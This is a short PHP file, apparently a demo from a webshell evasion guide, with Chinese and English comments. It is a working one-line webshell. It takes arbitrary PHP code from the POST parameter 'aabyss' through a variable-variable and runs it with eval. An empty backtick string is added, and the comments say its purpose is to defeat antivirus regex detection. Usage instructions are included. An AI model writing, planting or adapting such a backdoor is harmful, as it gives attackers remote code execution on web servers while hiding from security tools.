<?php
// Demo for Guide 2.3 Special Strings | 手册 2.3 特殊字符串
// 通过特殊字符串（反引号空串）干扰杀软正则判断
// 用法 Usage: POST aabyss=<php_code>
$f = 'hello';
$$f = $_POST['aabyss'];
eval(``.$hello);
